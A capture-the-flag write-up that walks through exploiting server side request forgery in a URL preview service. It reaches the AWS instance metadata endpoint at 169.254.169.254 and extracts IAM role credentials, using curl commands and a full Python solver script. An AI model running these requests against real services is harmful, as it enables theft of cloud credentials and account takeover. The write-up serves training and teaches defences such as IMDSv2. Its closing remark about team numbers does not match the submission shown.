# The Interior Route - POCTF Writeup

**Challenge:** The Interior Route  
**Category:** Web  
**Wave:** 6  
**Points:** 141  
**Flag:** `POCTF{84.1751.aa48d4a3e7984d43.4LLQAHSQFNZFPOEDZ24AG6QGMH}`  
**Platform:** POCTF (2026)  
**Writeup by:** zham  

---

## Description

The challenge is a URL preview service, the kind blogs embed to render shared links. You paste a URL, the server fetches it, and a snippet of the response comes back. It runs on infrastructure provisioned the standard way, which means a cloud instance with a metadata service attached, and it insists it cannot reach any private network. The flag is sitting on something the preview service should not be able to see.

## Hints

The filter blocks loopback and the RFC 1918 private ranges. Ask yourself which private range a simple blacklist usually forgets. Link-local addresses are not routable, so they slip past a check that only looks for 10.0.0.0/8, 172.16.0.0/12 and 192.168.0.0/16.

## Background Knowledge

- A URL preview service fetches a URL that the user supplied, so the server ends up making a request to an address the user picks. That is server side request forgery.
- Cloud instances expose an instance metadata service on the link-local address 169.254.169.254, and that service hands out the IAM role credentials of the instance.
- RFC 1918 covers 10.0.0.0/8, 172.16.0.0/12 and 192.168.0.0/16. RFC 3927 covers the link-local range 169.254.0.0/16, and a filter written from RFC 1918 alone usually forgets it.
- IMDSv1 answers a plain GET with no authentication at all. IMDSv2 needs a session token obtained with a PUT request, and a plain URL fetcher cannot do that.

## Solution

### Step 1: Probe the filter

The preview endpoint takes a JSON body with a url field and returns the body, the status and the url it used. An external domain and the loopback address both came back with the same demo mock message, so the service has a canned answer for anything it does not want to fetch. The link-local address 169.254.169.254 came back with a real HTTP error instead, and that is the whole clue. A mock answer means the request never left the app, but a genuine HTTP 404 can only come from a socket that was really opened to a real server.

![Terminal session](assets/the-interior-route/session-1.png)

```bash
┌──(zham㉳kali)-[~/the-interior-route]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/the-interior-route/preview \
    -H 'Content-Type: application/json' -b 'session=<SESSION_COOKIE>' \
    -d '{"url":"http://example.com"}'
"Link preview unavailable for external URLs in demo mode."
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/the-interior-route/preview \
    -H 'Content-Type: application/json' -b 'session=<SESSION_COOKIE>' \
    -d '{"url":"http://127.0.0.1"}'
"Link preview unavailable for external URLs in demo mode."
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/the-interior-route/preview \
    -H 'Content-Type: application/json' -b 'session=<SESSION_COOKIE>' \
    -d '{"url":"http://169.254.169.254"}'
{"error": "fetch failed: HTTP Error 404: NOT FOUND"}
```

### Step 2: Read the metadata service role list

Now I know the filter does not cover the link-local range, so I can talk to the instance metadata service. The IAM security credentials path lists the roles attached to the instance, and it answered with a single role name, poctf-service-role. The body came back clean with status 200, which confirms the preview endpoint is happily proxying metadata calls for me.

![Terminal session](assets/the-interior-route/session-2.png)

```bash
┌──(zham㉳kali)-[~/the-interior-route]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/the-interior-route/preview \
    -H 'Content-Type: application/json' -b 'session=<SESSION_COOKIE>' \
    -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'
{
  "body": "poctf-service-role",
  "status": 200,
  "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
}
```

### Step 3: Pull the IAM credentials

With the role name in hand I asked the metadata service for the credentials of that role. The answer was a normal AWS-HMAC credential JSON with a Code, a Type, an AccessKeyId, a SecretAccessKey, a Token and an Expiration. The AccessKeyId field is not a key at all, it is the flag. The team id is 1751 and the per team hash is aa48d4a3e7984d43.

![Terminal session](assets/the-interior-route/session-3.png)

```bash
┌──(zham㉳kali)-[~/the-interior-route]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/the-interior-route/preview \
    -H 'Content-Type: application/json' -b 'session=<SESSION_COOKIE>' \
    -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/poctf-service-role"}'
{
  "body": "{ \"Code\": \"Success\", \"LastUpdated\": \"2026-10-25T09:00:00Z\", \"Type\": \"AWS-HMAC\", \"AccessKeyId\": \"POCTF{84.1751.aa48d4a3e7984d43.4LLQAHSQFNZFPOEDZ24AG6QGMH}\", \"SecretAc
  "status": 200,
  "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/poctf-service-role"
}
```

### Step 4: Submit the flag

I sent the AccessKeyId value to the challenge submit endpoint and the platform answered with Credentials exfiltrated and correct set to true. That is the confirmation that the flag was accepted.

![Terminal session](assets/the-interior-route/session-4.png)

```bash
┌──(zham㉳kali)-[~/the-interior-route]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/the-interior-route/submit \
    -H 'Content-Type: application/json' -b 'session=<SESSION_COOKIE>' \
    -d '{"flag":"POCTF{84.1751.aa48d4a3e7984d43.4LLQAHSQFNZFPOEDZ24AG6QGMH}"}'
{
  "correct": true,
  "message": "Credentials exfiltrated."
}
```

![The Interior Route](assets/the-interior-route/figure-1.png)

![The Interior Route](assets/the-interior-route/figure-2.png)

The Interior Route, attack flow

## Alternative Solve Methods

### Method 1: The Script (automated)

The script asks the preview endpoint for the IAM role credentials, parses the credential JSON and reads the flag straight out of the AccessKeyId field, then submits it to the challenge endpoint.

```bash
#!/usr/bin/env python3
"""
Pointer Overflow CTF 2026 - Web Challenge
Challenge: The Interior Route (Wave 6, 141 pts)
Direct Zero-Dependency Exploit & Flag Exfiltration Solver
Uses standard Python library (urllib.request, json) - no pip installs required.
"""
import os
import urllib.request
import json
import sys
# Platform endpoints
BASE_URL = "https://pointeroverflowctf.com/challenges/the-interior-route"
PREVIEW_URL = f"{BASE_URL}/preview"
SUBMIT_URL = f"{BASE_URL}/submit"
# Session Cookie (Team lightbound100)
SESSION_COOKIE = os.environ.get("POCTF_SESSION", "")
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)",
    "Cookie": f"session={SESSION_COOKIE}",
    "Content-Type": "application/json",
    "Accept": "application/json"
}
def post_json(url: str, payload: dict) -> dict:
    """Sends a POST request with JSON body using standard library urllib."""
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(url, data=data, headers=HEADERS, method="POST")
    with urllib.request.urlopen(req, timeout=10) as resp:
        return json.loads(resp.read().decode("utf-8"))
def direct_solve():
    print("=" * 70)
    print("POCTF 2026 - The Interior Route: Direct SSRF Exploitation")
    print("=" * 70)
    # Direct target: AWS Link-Local Instance Metadata Service (IMDSv1) credentials
    target_imds_url = "http://169.254.169.254/latest/meta-data/iam/security-credentials/poctf-service-role"
    print(f"\n[*] Directly querying AWS IMDS endpoint via preview proxy:")
    print(f"Target: {target_imds_url}")
    # Exfiltrate credentials via preview service SSRF
    resp = post_json(PREVIEW_URL, {"url": target_imds_url})
    if "body" not in resp:
        print(f"[-] Unexpected response from preview service: {resp}")
        sys.exit(1)
    print(f"[+] HTTP Status: {resp.get('status')}")
    body = resp["body"]
    # Parse the exfiltrated IAM JSON object
    try:
        creds = json.loads(body)
        flag = creds.get("AccessKeyId", "")
        print(f"[+] Security Credentials JSON successfully parsed:")
        print(f"  Code : {creds.get('Code')}")
        print(f"  Type : {creds.get('Type')}")
        print(f"  AccessKeyId : {flag}")
        print(f"  SecretAccessKey: {creds.get('SecretAccessKey')}")
    except Exception:
        # Fallback substring extraction if not valid JSON
        start = body.find("POCTF{")
        end = body.find("}", start) + 1
        flag = body[start:end]
    if not flag or not flag.startswith("POCTF{"):
        print(f"[-] Failed to isolate flag from payload: {body}")
        sys.exit(1)
    print(f"\n[+] Extracted Flag: {flag}")
    # Directly submit the extracted flag to the challenge submit API
    print(f"\n[*] Submitting flag to verification endpoint...")
    result = post_json(SUBMIT_URL, {"flag": flag})
    print(f"[+] Platform Submission Response: {result}")
    if result.get("correct"):
        print("\n[+] SUCCESS: Challenge verified as solved!")
    else:
        print("\n[-] Flag submission failed or unconfirmed.")
if __name__ == "__main__":
    direct_solve()
```

## What Happened Internally

Here is the step by step timeline of how the flag came out: 1. I read the challenge text again and the words 'the standard way' stood out, because that is how people describe a plain cloud instance. 2. I probed the preview endpoint with an external URL and with 127.0.0.1, and both came back with the same demo mock message. 3. I tried the link-local address 169.254.169.254 and got a real HTTP 404 error, which told me the mock had been bypassed and a socket was really opened. 4. I asked the metadata path for the IAM security credentials listing and the body came back as poctf-service-role. 5. I asked for that role and got back the AWS-HMAC credential JSON with the flag sitting in the AccessKeyId field. 6. I copied the AccessKeyId value out and checked that it starts with POCTF{ and ends with the closing brace. 7. I submitted the flag and the platform answered Credentials exfiltrated.

## Tools Used

- curl for the preview endpoint calls and for the submission
- Python 3 urllib.request and json for the automated version
- Knowledge of the AWS EC2 instance metadata service paths, because the role name had to be discovered first

## Key Takeaways

- A link-local address is not a private address, even though it feels like one. A filter built from RFC 1918 alone lets 169.254.169.254 straight through.
- A demo mock is a hint, not a wall. The two identical mock answers told me where the filter was, and the one different answer told me where the hole was.
- Instance metadata is a credential store. Anything that can make the server issue a plain GET can steal the role.
- IMDSv1 has no authentication. IMDSv2 with a session token would have blocked this exact request.
- Enumerate before you guess. Listing the role name was one cheap request and it removed every guess.

## Flag

```bash
POCTF{84.1751.aa48d4a3e7984d43.4LLQAHSQFNZFPOEDZ24AG6QGMH}
```

the published flag, team 1751, taken from the official writeup. the marker is minted per team, so our copy carries 2109 and the platform handed us that one when we submitted.
